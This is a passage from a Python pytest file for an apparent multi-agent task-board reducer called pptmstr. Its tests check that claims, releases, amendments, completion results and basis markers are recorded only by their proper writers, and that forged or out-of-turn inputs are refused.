    store.apply(TaskClaimRequested(ROOT, request_id="k3"))

    tasks = store.snapshot().tasks
    assert [t.state for t in tasks.values()] == [TaskState.PENDING, TaskState.PENDING]


def test_releasing_the_same_task_twice_records_the_agent_once() -> None:
    """
    The tuple grows per agent, not per release, which is what bounds it without a
    cap: its ceiling is the number of agents that have ever run against this board.
    A cap would have to answer "which release do we forget?", and the only safe
    answer to that is the one that reintroduces the loop.
    """
    store = _two_tasks()
    for request in ("k1", "k2"):
        store.apply(TaskClaimRequested(ROOT, request_id=request, task_id="t1"))
        store.apply(TaskReleased(ROOT, "t1", request_id=f"x-{request}"))

    assert store.snapshot().tasks["t1"].released_by == (ROOT,)


def test_two_agents_declining_one_task_are_both_recorded() -> None:
    store = _two_tasks()
    for node in (ROOT, CHILD):
        store.apply(TaskClaimRequested(node, request_id=f"k-{node[1]}", task_id="t1"))
        store.apply(TaskReleased(node, "t1", request_id=f"x-{node[1]}"))

    assert store.snapshot().tasks["t1"].released_by == (ROOT, CHILD)


def test_a_refused_release_records_no_refusal_against_the_task() -> None:
    """
    The guard `TaskReleased` already had, extended to the new field. A node that
    does not hold the task cannot release it, and it must not be able to mark the
    task as declined either -- that would be a way to make work invisible to an
    agent that never touched it.
    """
    store = _two_tasks()
    store.apply(TaskClaimRequested(ROOT, request_id="k1", task_id="t1"))

    store.apply(TaskReleased(CHILD, "t1", request_id="x1"))

    assert store.snapshot().tasks["t1"].released_by == ()


def test_an_amended_specification_is_offered_again_to_the_agent_that_declined_it() -> None:
    """
    An agent that gave a task back declined the specification it was holding, and an
    amendment replaces exactly that. Holding the refusal against a spec nobody can
    now read would be judging an offer that no longer exists -- and this is the only
    route by which a task every agent has declined returns to circulation without
    somebody naming its id.
    """
    store = _two_tasks()
    store.apply(TaskClaimRequested(ROOT, request_id="k1", task_id="t1"))
    store.apply(TaskReleased(ROOT, "t1", request_id="x1"))

    store.apply(TaskAmended(task_id="t1", detail="the part that was missing"))
    store.apply(TaskClaimRequested(ROOT, request_id="k2"))

    assert store.snapshot().tasks["t1"].claimed_by == ROOT


# -- the same node id, spawned again --------------------------------------------
#
# A session resumed inside one pptmstr process announces itself under the node id
# of the session it continues. These two state what the reducer does with that
# today. They are measurements and not a specification: what a continued session
# should inherit is an open question in
# planning/2026-10-07-a-session-can-continue-under-a-different-mode.md (O3), and a
# decision there is expected to change these assertions.


def test_spawning_a_root_that_already_exists_replaces_its_record_and_keeps_its_children() -> None:
    """
    ``AgentSpawned`` assigns the node's record without consulting the one it has.

    The relaunch's transcript is the only one the snapshot then holds, and the
    usage, the end time and the start time are the new launch's. Nothing is done to
    the rest of the subtree: a sub-agent of the earlier process is still a node
    under this root, in the state it was last reported in.
    """
    before, after = Transcript(), Transcript()
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), transcript=before))
    store.apply(spawn(CHILD, parent=ROOT))
    store.apply(StateChanged(CHILD, AgentState.THINKING))
    store.apply(UsageAccrued(ROOT, UsageRollup(input_tokens=100, output_tokens=50)))
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=5.0))

    store.apply(dataclasses.replace(spawn(ROOT, at=9.0), transcript=after))

    snap = store.snapshot()
    root = snap.nodes[ROOT]
    assert root.transcript is after
    assert all(rec.transcript is not before for rec in snap.nodes.values())
    assert root.state is AgentState.SPAWNING
    assert (root.started_at, root.ended_at) == (9.0, None)
    assert root.usage == UsageRollup()

    child = snap.nodes[CHILD]
    assert child.parent == ROOT
    assert child.state is AgentState.THINKING
    assert snap.order == (ROOT, CHILD)
    # The orphan counts as work in progress, so the application does not idle.
    assert snap.any_active


def test_a_task_claimed_by_a_subagent_stays_claimed_by_it_when_its_root_is_spawned_again() -> None:
    """
    The board is keyed by session id and the relaunch does not touch it.

    The declared tasks are still on the continued session's board. A task held
    by a sub-agent stays CLAIMED by that node, and while the store still has
    that sub-agent as running the continued root can neither claim the task nor
    release it: the earlier run has not finished ending, and an agent that has
    not ended is nobody's to take work from (``Snapshot.of_earlier_run``).
    """
    store = _two_tasks()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, parent=ROOT))
    store.apply(TaskClaimRequested(CHILD, request_id="k1", task_id="t1"))
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=5.0))

    store.apply(spawn(ROOT, at=9.0))

    tasks = store.snapshot().tasks
    assert all(task.belongs_to(ROOT[0]) for task in tasks.values())
    assert (tasks["t1"].state, tasks["t1"].claimed_by) == (TaskState.CLAIMED, CHILD)

    claim = store.apply(TaskClaimRequested(ROOT, request_id="k2", task_id="t1"))
    assert claim == (ClaimSettled(request_id="k2", task=None, refusal=ClaimRefusal.HELD),)
    release = store.apply(TaskReleased(ROOT, "t1", request_id="k3"))
    assert [getattr(effect, "refusal", None) for effect in release] == [TaskRefusal.NOT_YOURS]
    assert store.snapshot().tasks["t1"].claimed_by == CHILD

    # Everything nobody held is still there to take.
    store.apply(TaskClaimRequested(ROOT, request_id="k4"))
    assert store.snapshot().tasks["t2"].claimed_by == ROOT


def test_a_late_end_from_the_run_a_relaunch_replaced_finishes_the_relaunched_record() -> None:
    """
    The reducer attributes an intent by node id, and two runs of one id share it.

    A closed run reports DONE while it unwinds. Applied after the relaunch's
    announce, that end lands on the relaunch's record, and a declared end is final:
    the live session's next ``StateChanged`` is dropped and it reads as finished.
    The reducer cannot tell the two runs apart, so the order is the emitter's to
    keep -- ``SessionPool`` holds a relaunch's announce until the run before it has
    ended.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(ROOT, at=9.0))
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=10.0))
    store.apply(StateChanged(ROOT, AgentState.THINKING))

    root = store.snapshot().nodes[ROOT]
    assert root.state is AgentState.DONE
    assert (root.started_at, root.ended_at) == (9.0, 10.0)

    # The order the pool keeps: the replaced run's end, then the announce.
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=10.0))
    store.apply(spawn(ROOT, at=11.0))
    store.apply(StateChanged(ROOT, AgentState.THINKING))

    root = store.snapshot().nodes[ROOT]
    assert root.state is AgentState.THINKING
    assert root.ended_at is None


# -- a finished task carries its result ---------------------------------------------
#
# Driven through ``_apply`` rather than a ``Store``: the property is the reducer's,
# and the arm that holds it is a pure function of the snapshot and the intent.

_LEAD: NodeId = ("sess-r", None)
_DEV: NodeId = ("sess-r", "agent-dev")
_QA: NodeId = ("sess-r", "agent-qa")


def _reduced(*intents: object) -> Snapshot:
    from pptmstr.store import _apply

    snap = Snapshot.empty()
    for at, intent in enumerate(intents):
        snap, _ = _apply(snap, intent, float(at))  # type: ignore[arg-type]
    return snap


def _claimed_by_dev(task: Task | None = None) -> tuple[object, object]:
    return (
        TaskDeclared(task or Task(id="t1", title="do t1"), node_id=_LEAD),
        TaskClaimRequested(_DEV, request_id="k1", task_id="t1"),
    )


def test_a_completion_puts_its_result_on_the_task() -> None:
    snap = _reduced(
        *_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, result="ran 12 tests; lint not run")
    )

    done = snap.tasks["t1"]
    assert done.state is TaskState.COMPLETED
    assert done.result == "ran 12 tests; lint not run"


def test_a_completion_with_no_result_is_the_record_it_always_was() -> None:
    """
    The off path, compared as a whole record rather than field by field: a
    completion that says nothing must leave exactly what a completion left before
    the field existed, with the new field at its default.
    """
    before = _reduced(*_claimed_by_dev()).tasks["t1"]
    after = _reduced(*_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0)).tasks["t1"]

    assert after == dataclasses.replace(before, state=TaskState.COMPLETED, completed_at=3.0)
    assert after.result == ""


def test_a_result_is_not_taken_from_a_node_that_does_not_hold_the_task() -> None:
    """
    The hazard is a result attributed to work its author did not do. The intruder's
    text has to be supplied for this to mean anything: a refused completion that
    carried no result would leave the field empty whether or not the guard covers it.
    """
    snap = _reduced(*_claimed_by_dev(), TaskCompleted(_QA, "t1", at=3.0, result="done, trust me"))

    assert snap.tasks["t1"].state is TaskState.CLAIMED
    assert snap.tasks["t1"].result == ""


def test_a_result_cannot_be_rewritten_once_the_task_is_complete() -> None:
    """
    COMPLETED is terminal, which is why nothing has to clear a result. A second
    completion is refused as ALREADY_COMPLETE, and it must be refused whole -- by
    the owner as much as by anyone else.
    """
    snap = _reduced(
        *_claimed_by_dev(),
        TaskCompleted(_DEV, "t1", at=3.0, result="the first account"),
        TaskCompleted(_DEV, "t1", at=4.0, result="a second thought"),
        TaskCompleted(_QA, "t1", at=5.0, result="somebody else's"),
    )

    assert snap.tasks["t1"].result == "the first account"
    assert snap.tasks["t1"].completed_at == 3.0


def test_a_declaration_cannot_arrive_carrying_a_result() -> None:
    """
    The completion arm is the field's one writer. ``TaskDeclared`` is handed a whole
    ``Task``, so a record built with a result already on it is the adversarial
    input, and it has to land blank.
    """
    forged = Task(id="t1", title="do t1", result="already done, nothing to see")
    snap = _reduced(TaskDeclared(forged, node_id=_LEAD))

    assert snap.tasks["t1"].result == ""


def test_a_declaration_cannot_arrive_claimed_finished_or_declined() -> None:
    """
    Each of these has one writer -- the claim arm, the completion arm, the release
    arm, the write sensor -- and a declaration is none of them. The adversarial
    input is a record with every one already set: it has to land as a task nobody
    has touched, and stay claimable.
    """
    forged = Task(
        id="t1",
        title="do t1",
        state=TaskState.COMPLETED,
        claimed_by=_DEV,
        completed_at=9.0,
        released_by=(_QA,),
        released_at=5.0,
        writes=ApprovedWrites(paths=("a.py",), lines_added=3),
        superseded=(TaskVersion("an earlier text", "", None, replaced_at=1.0),),
        claimed_version=4,
        held_by=(_LEAD,),
    )
    snap = _reduced(TaskDeclared(forged, node_id=_LEAD))

    assert snap.tasks["t1"] == Task(id="t1", title="do t1", declared_by=_LEAD)

    claimed = _reduced(
        TaskDeclared(forged, node_id=_LEAD),
        TaskClaimRequested(_QA, request_id="k1", task_id="t1"),
    )
    assert (claimed.tasks["t1"].state, claimed.tasks["t1"].claimed_by) == (TaskState.CLAIMED, _QA)


def test_amending_a_finished_task_keeps_what_was_reported() -> None:
    """An amendment rewrites what was asked. What was reported is not its to change."""
    snap = _reduced(
        *_claimed_by_dev(),
        TaskCompleted(_DEV, "t1", at=3.0, result="built as specified"),
        TaskAmended("t1", detail="a different specification"),
    )

    assert snap.tasks["t1"].detail == "a different specification"
    assert snap.tasks["t1"].result == "built as specified"


def test_a_released_task_has_no_result_for_its_next_owner_to_inherit() -> None:
    """
    Release is the one way a task changes hands, and it happens only before
    completion -- so the next owner starts from a blank result by construction.
    Pinned because it is the reason no arm clears the field.
    """
    snap = _reduced(
        *_claimed_by_dev(),
        TaskReleased(_DEV, "t1"),
        TaskClaimRequested(_QA, request_id="k2", task_id="t1"),
    )

    assert snap.tasks["t1"].claimed_by == _QA
    assert snap.tasks["t1"].result == ""


def test_a_result_reaches_the_board_read_the_reducer_answers() -> None:
    """
    Stored is not delivered. The reply to ``BoardRead`` is built from the snapshot
    by the same arm table, and a result the projection dropped would be on the
    record and in front of nobody.
    """
    from pptmstr.effects import BoardDelivered
    from pptmstr.intents import BoardRead
    from pptmstr.store import _apply

    snap = _reduced(*_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, result="ran it"))
    _, effects = _apply(snap, BoardRead(_QA, request_id="b1"), 9.0)

    (delivered,) = effects
    assert isinstance(delivered, BoardDelivered)
    assert [(t.id, t.result) for t in delivered.tasks] == [("t1", "ran it")]


# -- how an author says it knows ----------------------------------------------------
#
# The reducer stores the marker as given and derives nothing from it. What these pin
# is where it may come from and when it has to go.


def test_a_declaration_keeps_the_basis_its_declarer_gave_and_invents_none() -> None:
    snap = _reduced(
        TaskDeclared(Task(id="t1", title="x", detail="d", basis=Basis.RELAYED), node_id=_LEAD),
        TaskDeclared(Task(id="t2", title="x", detail="d"), node_id=_LEAD),
    )

    assert snap.tasks["t1"].basis is Basis.RELAYED
    assert snap.tasks["t2"].basis is None


def test_a_concern_keeps_the_basis_its_sender_gave_through_an_operators_edit() -> None:
    """
    The edit changes the body and marks it edited; the sender's statement about
    what it wrote stays the sender's, and the two are read together.
    """
    from pptmstr.intents import ConcernEdited, ConcernPosted

    def posted(cid: str, basis: Basis | None) -> ConcernPosted:
        return ConcernPosted(
            _QA,
            Concern(
                id=cid,
                sender=_QA,
                recipient=_DEV,
                subject="s",
                body="b",
                posted_at=1.0,
                basis=basis,
                channel=None,
            ),
        )

    snap = _reduced(
        posted("c1", Basis.READ), posted("c2", None), ConcernEdited("c1", body="rewritten")
    )

    assert (snap.concerns["c1"].basis, snap.concerns["c1"].edited) == (Basis.READ, True)
    assert snap.concerns["c2"].basis is None


def test_a_results_basis_is_the_claimers_and_the_specifications_stays_the_declarers() -> None:
    """
    Two texts, two authors, two standings. A specification relayed from a reviewer
    and completed by a builder that ran it is the ordinary case, and a single
    shared field would have the completion promote the specification to RUN.
    """
    snap = _reduced(
        *_claimed_by_dev(Task(id="t1", title="x", detail="d", basis=Basis.RELAYED)),
        TaskCompleted(_DEV, "t1", at=3.0, result="ran it", basis=Basis.RUN),
    )

    assert snap.tasks["t1"].basis is Basis.RELAYED
    assert snap.tasks["t1"].result_basis is Basis.RUN


def test_a_basis_with_no_result_to_qualify_is_not_kept() -> None:
    snap = _reduced(*_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, basis=Basis.RUN))

    assert snap.tasks["t1"].state is TaskState.COMPLETED
    assert snap.tasks["t1"].result_basis is None


def test_a_result_of_nothing_but_whitespace_is_stored_as_no_result() -> None:
    """
    The bus strips before it emits, and it is not the only emitter. A blank the
    reducer kept would be a result every surface tests for truth and finds: a
    heading over nothing, and a basis vouching for it.
    """
    snap = _reduced(
        *_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, result=" \n\t ", basis=Basis.RUN)
    )

    assert snap.tasks["t1"].state is TaskState.COMPLETED
    assert snap.tasks["t1"].result == ""
    assert snap.tasks["t1"].result_basis is None


def test_a_refused_completion_leaves_no_basis_behind() -> None:
    snap = _reduced(
        *_claimed_by_dev(), TaskCompleted(_QA, "t1", at=3.0, result="done", basis=Basis.RUN)
    )

    assert snap.tasks["t1"].result_basis is None


def test_a_declaration_cannot_arrive_already_vouching_for_a_result() -> None:
    forged = Task(id="t1", title="x", result="done", result_basis=Basis.RUN)
    snap = _reduced(TaskDeclared(forged, node_id=_LEAD))

    assert snap.tasks["t1"].result_basis is None


def test_an_amended_specification_no_longer_carries_its_declarers_basis() -> None:
    """
    The hazard is the board showing a standing stronger than its author stated.
    After an amendment the text is the operator's and the operator stated none, so
    "says: run" over it would be the declarer vouching for words it did not write.
    The result's basis is about a different text and stays.
    """
    snap = _reduced(
        *_claimed_by_dev(Task(id="t1", title="x", detail="measured: 81 frames", basis=Basis.RUN)),
        TaskCompleted(_DEV, "t1", at=3.0, result="ran it", basis=Basis.READ),
        TaskAmended("t1", detail="a different specification"),
    )

    assert snap.tasks["t1"].basis is None
    assert snap.tasks["t1"].result_basis is Basis.READ


@pytest.mark.parametrize("held_to", [None, "a new sentence.", ""])
def test_an_amendment_that_leaves_the_specification_as_it_was_keeps_its_basis(
    held_to: str | None,
) -> None:
    """
    The basis goes with the text it described, so it stays while that text does.
    An amendment that changed only the property -- or nothing -- replaced no word
    the declarer wrote, and "basis unstated" over them would erase the one warning
    the declarer did give.
    """
    snap = _reduced(
        TaskDeclared(
            Task(id="t1", title="x", detail="as the reviewer put it", basis=Basis.RELAYED),
            node_id=_LEAD,
        ),
        TaskAmended("t1", detail="as the reviewer put it", property=held_to),
    )

    assert snap.tasks["t1"].basis is Basis.RELAYED
    assert snap.tasks["t1"].property == (held_to or "")


def test_an_amendment_that_changes_one_character_of_the_specification_drops_its_basis() -> None:
    snap = _reduced(
        TaskDeclared(Task(id="t1", title="x", detail="81 frames", basis=Basis.RUN), node_id=_LEAD),
        TaskAmended("t1", detail="81 frames "),
    )

    assert snap.tasks["t1"].basis is None


# -- a property, what was not run, and an incident ----------------------------------
#
# Each is stored by the arm that owns its record and by no other. What these pin is
# when each survives: a property through an amendment that did not mention it, a
# list of what was not run only from the claimer, an incident mark through an
# operator's edit.

_HELD = "A row is never dropped to make the board fit."


def test_a_declared_property_lands_on_the_task_as_one_line() -> None:
    snap = _reduced(
        TaskDeclared(Task(id="t1", title="x", property="  never\n lose a row. "), node_id=_LEAD),
        TaskDeclared(Task(id="t2", title="x"), node_id=_LEAD),
    )

    assert snap.tasks["t1"].property == "never lose a row."
    assert snap.tasks["t2"].property == ""


def test_amending_the_specification_leaves_the_property_it_did_not_mention() -> None:
    """
    The existing ``TaskAmended(task_id, detail)`` shape. The operator rewrote a
    paragraph; the sentence the work is held to was approved at the declaration
    and is not withdrawn by silence.
    """
    snap = _reduced(
        TaskDeclared(Task(id="t1", title="x", detail="old", property=_HELD), node_id=_LEAD),
        TaskAmended("t1", detail="new"),
    )

    assert (snap.tasks["t1"].detail, snap.tasks["t1"].property) == ("new", _HELD)


@pytest.mark.parametrize(("given", "stored"), [("  a new\n one. ", "a new one."), ("", "")])
def test_an_amendment_that_carries_a_property_replaces_or_withdraws_it(
    given: str, stored: str
) -> None:
    snap = _reduced(
        TaskDeclared(Task(id="t1", title="x", detail="old", property=_HELD), node_id=_LEAD),
        TaskAmended("t1", detail="old", property=given),
    )

    assert snap.tasks["t1"].property == stored


def test_what_was_not_run_is_written_by_the_claimers_completion_and_nothing_else() -> None:
    """
    Three writers that must not be one: a declaration carrying a forged list, a
    completion from a node that does not hold the task, and the claimer's own.
    """
    forged = _reduced(TaskDeclared(Task(id="t1", title="x", not_run=""), node_id=_LEAD))
    stale = _reduced(*_claimed_by_dev(), TaskCompleted(_QA, "t1", at=3.0, not_run="the probe"))
    owned = _reduced(*_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, not_run="the probe"))

    assert forged.tasks["t1"].not_run is None
    assert stale.tasks["t1"].not_run is None
    assert owned.tasks["t1"].not_run == "the probe"


@pytest.mark.parametrize(
    ("result", "given", "stored"),
    [
        ("ran it", None, None),
        ("ran it", "", ""),
        ("ran it", "the probe", "the probe"),
        # "Nothing my result names was left unrun" with no result names nothing.
        ("", "", None),
        ("", "the probe", "the probe"),
        ("", None, None),
        # A result of nothing but whitespace is no result, whoever built the intent.
        ("  \n\t", "", None),
        ("  \n\t", "the probe", "the probe"),
        # A list of nothing but whitespace names nothing and states nothing.
        ("ran it", " \n ", None),
        ("", " \n ", None),
    ],
)
def test_a_statement_that_nothing_was_left_unrun_is_kept_only_beside_a_result(
    result: str, given: str | None, stored: str | None
) -> None:
    snap = _reduced(
        *_claimed_by_dev(), TaskCompleted(_DEV, "t1", at=3.0, result=result, not_run=given)
    )

    assert snap.tasks["t1"].not_run == stored


def test_amending_a_finished_task_leaves_what_its_claimer_said_was_not_run() -> None:
    snap = _reduced(
        *_claimed_by_dev(),
        TaskCompleted(_DEV, "t1", at=3.0, result="ran it", not_run="the probe"),
        TaskAmended("t1", detail="a different specification"),
    )

    assert snap.tasks["t1"].not_run == "the probe"


def test_an_incident_mark_is_filed_as_given_and_survives_an_operators_edit() -> None:
    from pptmstr.intents import ConcernEdited, ConcernPosted

    def posted(cid: str, incident: bool) -> ConcernPosted:
        return ConcernPosted(
            _DEV,
            Concern(
                id=cid,
                sender=_DEV,
                recipient=_LEAD,
                subject="s",
                body="b",
                posted_at=1.0,
                incident=incident,
                channel=None,
            ),
        )

    snap = _reduced(posted("c1", True), posted("c2", False), ConcernEdited("c1", body="softer"))

    assert (snap.concerns["c1"].incident, snap.concerns["c1"].body) == (True, "softer")
    assert snap.concerns["c2"].incident is False


def test_an_incident_is_delivered_exactly_as_an_ordinary_concern_is() -> None:
    """
    Nothing gates on the mark. Two concerns that differ only in it are waiting in
    the same inbox in posting order, and one read delivers both.
    """
    from pptmstr.effects import InboxDelivered
    from pptmstr.intents import ConcernPosted, InboxRead
    from pptmstr.model import ConcernState
    from pptmstr.store import _apply

    def posted(cid: str, at: float, incident: bool) -> ConcernPosted:
        return ConcernPosted(
            _DEV,
            Concern(
                id=cid,
                sender=_DEV,
                recipient=_LEAD,
                subject="s",
                body="b",
                posted_at=at,
                incident=incident,
                channel=None,
            ),
        )

    snap = _reduced(posted("c1", 1.0, True), posted("c2", 2.0, False))
    assert [c.id for c in snap.inbox_of(_LEAD)] == ["c1", "c2"]

    after, effects = _apply(snap, InboxRead(_LEAD, request_id="r1", at=5.0), 5.0)
    (delivered,) = effects
    assert isinstance(delivered, InboxDelivered)
    assert [(c.id, c.incident) for c in delivered.concerns] == [("c1", True), ("c2", False)]
    assert {c.state for c in after.concerns.values()} == {ConcernState.DELIVERED}


# -- an amendment is a version ------------------------------------------------------
#
# Three things are pinned here. Who may replace a specification: the operator, and
# the agent that declared the task and has never held it -- and that such an agent
# may not afterwards claim it. That every text a task has had stays readable in
# order. And that a result names the version its author was handed, which is not
# always the one on the board when the result arrived.


def _amend(
    by: NodeId | None,
    detail: str | None,
    *,
    after: tuple[object, ...],
    property: str | None = None,
    basis: Basis | None = None,
    at: float | None = None,
) -> tuple[Snapshot, TaskRefusal | None, Snapshot]:
    """
    One amendment of t1, applied in a frame stamped 50 to the board the intents in
    ``after`` leave: that board, the refusal the amendment was answered with, and
    the board it left.
    """
    from pptmstr.effects import TaskWriteSettled
    from pptmstr.store import _apply

    before = _reduced(*after)
    amendment = TaskAmended(
        "t1", detail=detail, node_id=by, property=property, request_id="a1", at=at, basis=basis
    )
    landed, effects = _apply(before, amendment, 50.0)
    (settled,) = effects
    assert isinstance(settled, TaskWriteSettled) and settled.request_id == "a1"
    return before, settled.refusal, landed


_V1 = Task(id="t1", title="do t1", detail="first", property="never lose a row.", basis=Basis.RUN)


def _declared_v1() -> tuple[object, ...]:
    return (TaskDeclared(_V1, node_id=_LEAD),)


def test_an_amendment_keeps_the_text_it_replaced_with_who_replaced_it_and_when() -> None:
    _, refused, snap = _amend(None, "second", after=_declared_v1(), at=7.0)

    task = snap.tasks["t1"]
    assert refused is None
    assert (task.detail, task.version) == ("second", 2)
    assert task.superseded == (
        TaskVersion("first", "never lose a row.", Basis.RUN, replaced_at=7.0, replaced_by=None),
    )
    assert (task.amended_at, task.amended_by) == (7.0, None)


def test_an_amendment_with_no_clock_of_its_own_is_stamped_by_the_frame() -> None:
    _, _, snap = _amend(None, "second", after=_declared_v1())

    assert snap.tasks["t1"].amended_at == 50.0


def test_the_declarer_may_amend_a_task_it_does_not_hold_and_states_its_own_basis() -> None:
    """
    While another agent holds it, which is the case amendment exists for. The
    standing on the new text is the amender's; the claim is not disturbed.
    """
    _, refused, snap = _amend(_LEAD, "second", after=_claimed_by_dev(_V1), basis=Basis.READ)

    task = snap.tasks["t1"]
    assert refused is None
    assert (task.detail, task.basis, task.amended_by) == ("second", Basis.READ, _LEAD)
    assert (task.state, task.claimed_by) == (TaskState.CLAIMED, _DEV)


@pytest.mark.parametrize("amender", [_DEV, _QA], ids=["the holder", "a third agent"])
def test_an_agent_that_did_not_declare_a_task_cannot_amend_it(amender: NodeId) -> None:
    """
    The holder is the adversarial one: it is the agent the specification binds.
    """
    before, refused, after = _amend(amender, "easier", after=_claimed_by_dev(_V1), property="")

    assert refused is TaskRefusal.NOT_THE_DECLARER
    assert after.tasks["t1"] is before.tasks["t1"]


@pytest.mark.parametrize(
    "then",
    [
        (),
        (TaskCompleted(_LEAD, "t1", at=3.0, result="built"),),
        (TaskReleased(_LEAD, "t1"),),
    ],
    ids=["holds it", "finished it", "gave it back"],
)
def test_the_declarer_cannot_amend_a_task_it_holds_or_has_held(then: tuple[object, ...]) -> None:
    """
    The release is the one that matters: release, amend, claim again by id is three
    calls that would otherwise rewrite the specification an agent is working to,
    with the guard looking away at exactly the middle one.
    """
    held = (*_declared_v1(), TaskClaimRequested(_LEAD, request_id="k1", task_id="t1"), *then)
    before, refused, after = _amend(_LEAD, "easier", after=held, property="")

    assert refused is TaskRefusal.AMENDER_HELD_IT
    assert after.tasks["t1"] is before.tasks["t1"]


def test_an_operators_amendment_does_not_make_a_past_holder_eligible_to_amend() -> None:
    """
    An amendment empties ``released_by``, the operator's included. A guard that
    read "has held" off that list would forget the declarer ever held the task at
    exactly this point, and so would one that looked only at who holds it now.
    """
    held = (
        *_declared_v1(),
        TaskClaimRequested(_LEAD, request_id="k1", task_id="t1"),
        TaskReleased(_LEAD, "t1"),
        TaskAmended("t1", detail="the operator's"),
        TaskClaimRequested(_DEV, request_id="k2", task_id="t1"),
    )
    before, refused, after = _amend(_LEAD, "third", after=held)

    assert (before.tasks["t1"].released_by, before.tasks["t1"].claimed_by) == ((), _DEV)
    assert before.tasks["t1"].held_by == (_LEAD, _DEV)
    assert refused is TaskRefusal.AMENDER_HELD_IT
    assert after.tasks["t1"] is before.tasks["t1"]


def _claim(snap: Snapshot, by: NodeId, task_id: str | None = "t1") -> tuple[Snapshot, Task | None]:
    from pptmstr.store import _apply

    after, effects = _apply(snap, TaskClaimRequested(by, request_id="k9", task_id=task_id), 70.0)
    (settled,) = effects
    assert isinstance(settled, ClaimSettled)
    return after, settled.task


@pytest.mark.parametrize("task_id", ["t1", None], ids=["by id", "bare"])
def test_an_agent_that_amended_a_task_cannot_then_claim_it_and_another_agent_can(
    task_id: str | None,
) -> None:
    """
    Amend first, claim second is the other way round the same rule. The operator's
    later amendment does not clear it either: the lead still wrote a version.
    """
    _, refused, snap = _amend(_LEAD, "second", after=_declared_v1())
    snap = _reduced_from(snap, TaskAmended("t1", detail="third"))

    turned_away, nothing = _claim(snap, _LEAD, task_id)
    taken, won = _claim(snap, _DEV, task_id)

    assert refused is None
    assert nothing is None and turned_away.tasks["t1"] is snap.tasks["t1"]
    assert won is not None and taken.tasks["t1"].claimed_by == _DEV


def test_a_declarer_whose_amendment_changed_nothing_has_not_amended_and_may_claim() -> None:
    _, refused, snap = _amend(_LEAD, "first", after=_declared_v1())
    _, won = _claim(snap, _LEAD)

    assert refused is None and snap.tasks["t1"].superseded == ()
    assert won is not None and won.claimed_version == 1


def test_a_declarer_may_still_claim_a_task_as_it_declared_it() -> None:
    """
    The rule is about a specification replaced, not about declaring: a lead that
    keeps a task for itself is ordinary.
    """
    _, won = _claim(_reduced(*_declared_v1()), _LEAD)

    assert won is not None and won.held_by == (_LEAD,)


def test_everyone_who_ever_claimed_a_task_is_remembered_once_each_in_order() -> None:
    snap = _reduced(
        *_claimed_by_dev(_V1),
        TaskReleased(_DEV, "t1"),
        TaskClaimRequested(_QA, request_id="k2", task_id="t1"),
        TaskReleased(_QA, "t1"),
        TaskAmended("t1", detail="second"),
        TaskClaimRequested(_DEV, request_id="k3", task_id="t1"),
        TaskCompleted(_DEV, "t1", at=9.0),
    )

    assert snap.tasks["t1"].held_by == (_DEV, _QA)


def test_a_task_with_no_recorded_declarer_is_on_no_agents_board_and_the_operator_amends_it() -> (
    None
):
    undeclared = (TaskDeclared(_V1, node_id=None),)

    _, by_agent, _ = _amend(_LEAD, "second", after=undeclared)
    _, by_operator, snap = _amend(None, "second", after=undeclared)

    assert by_agent is TaskRefusal.NO_SUCH_TASK
    assert by_operator is None and snap.tasks["t1"].version == 2


def test_an_agent_amending_another_sessions_task_is_told_what_an_unknown_id_is_told() -> None:
    """
    The id is on a board the asker was never shown. "You did not declare it"
    would confirm that it exists there, which no other answer about a task does.
    """
    stranger: NodeId = ("sess-elsewhere", None)

    before, refused, after = _amend(stranger, "theirs now", after=_declared_v1())
    _, unknown, _ = _amend(stranger, "theirs now", after=())

    assert refused is unknown is TaskRefusal.NO_SUCH_TASK
    assert after.tasks["t1"] is before.tasks["t1"]


def test_an_amendment_that_sends_no_text_leaves_the_text_and_its_basis_standing() -> None:
    """
    A property-only amendment. The text is the store's, as it stands when the
    amendment is applied -- including an operator's rewrite that landed after
    the amender last read it, which a text sent back would have reverted.
    """
    rewritten = (*_declared_v1(), TaskAmended("t1", detail="the operator's text"))

    _, refused, snap = _amend(_LEAD, None, after=rewritten, property="never lose two.", at=7.0)

    task = snap.tasks["t1"]
    assert refused is None
    assert (task.detail, task.property, task.version) == (
        "the operator's text",
        "never lose two.",
        3,
    )
    assert task.superseded[-1] == TaskVersion(
        "the operator's text", "never lose a row.", None, replaced_at=7.0, replaced_by=_LEAD
    )


def test_an_amendment_that_sends_neither_text_nor_property_is_not_a_version() -> None:
    before, refused, after = _amend(_LEAD, None, after=_declared_v1(), basis=Basis.READ)

    assert refused is None
    assert (after.tasks["t1"].version, after.tasks["t1"].basis) == (1, Basis.RUN)
    assert after.tasks["t1"].detail == before.tasks["t1"].detail


def test_an_amendment_that_changes_nothing_is_not_a_version() -> None:
    """
    The editor sends the box touched or not. No version, the basis its author gave
    stays -- the amender's own is about no text of the amender's -- and the task is
    back in circulation for the agent that declined it, as before.
    """
    released = (*_claimed_by_dev(_V1), TaskReleased(_DEV, "t1"))
    before, refused, after = _amend(
        _LEAD, "first", after=released, property="never  lose a row.", basis=Basis.READ
    )

    assert before.tasks["t1"].released_by == (_DEV,)
    assert refused is None
    assert after.tasks["t1"].superseded == ()
    assert (after.tasks["t1"].version, after.tasks["t1"].basis) == (1, Basis.RUN)
    assert after.tasks["t1"].released_by == ()


@pytest.mark.parametrize("held_to", ["a new sentence.", ""])
def test_replacing_only_the_property_is_a_version_and_keeps_the_basis_of_the_text(
    held_to: str,
) -> None:
    """
    The property is the part of a specification the work is held to, so the one it
    used to state has to stay readable. The text beside it was not replaced, and
    neither is what its author said about it.
    """
    _, _, snap = _amend(_LEAD, "first", after=_declared_v1(), property=held_to, basis=Basis.READ)

    task = snap.tasks["t1"]
    assert (task.version, task.property, task.basis) == (2, held_to, Basis.RUN)
    assert [(v.detail, v.property) for v in task.superseded] == [("first", "never lose a row.")]


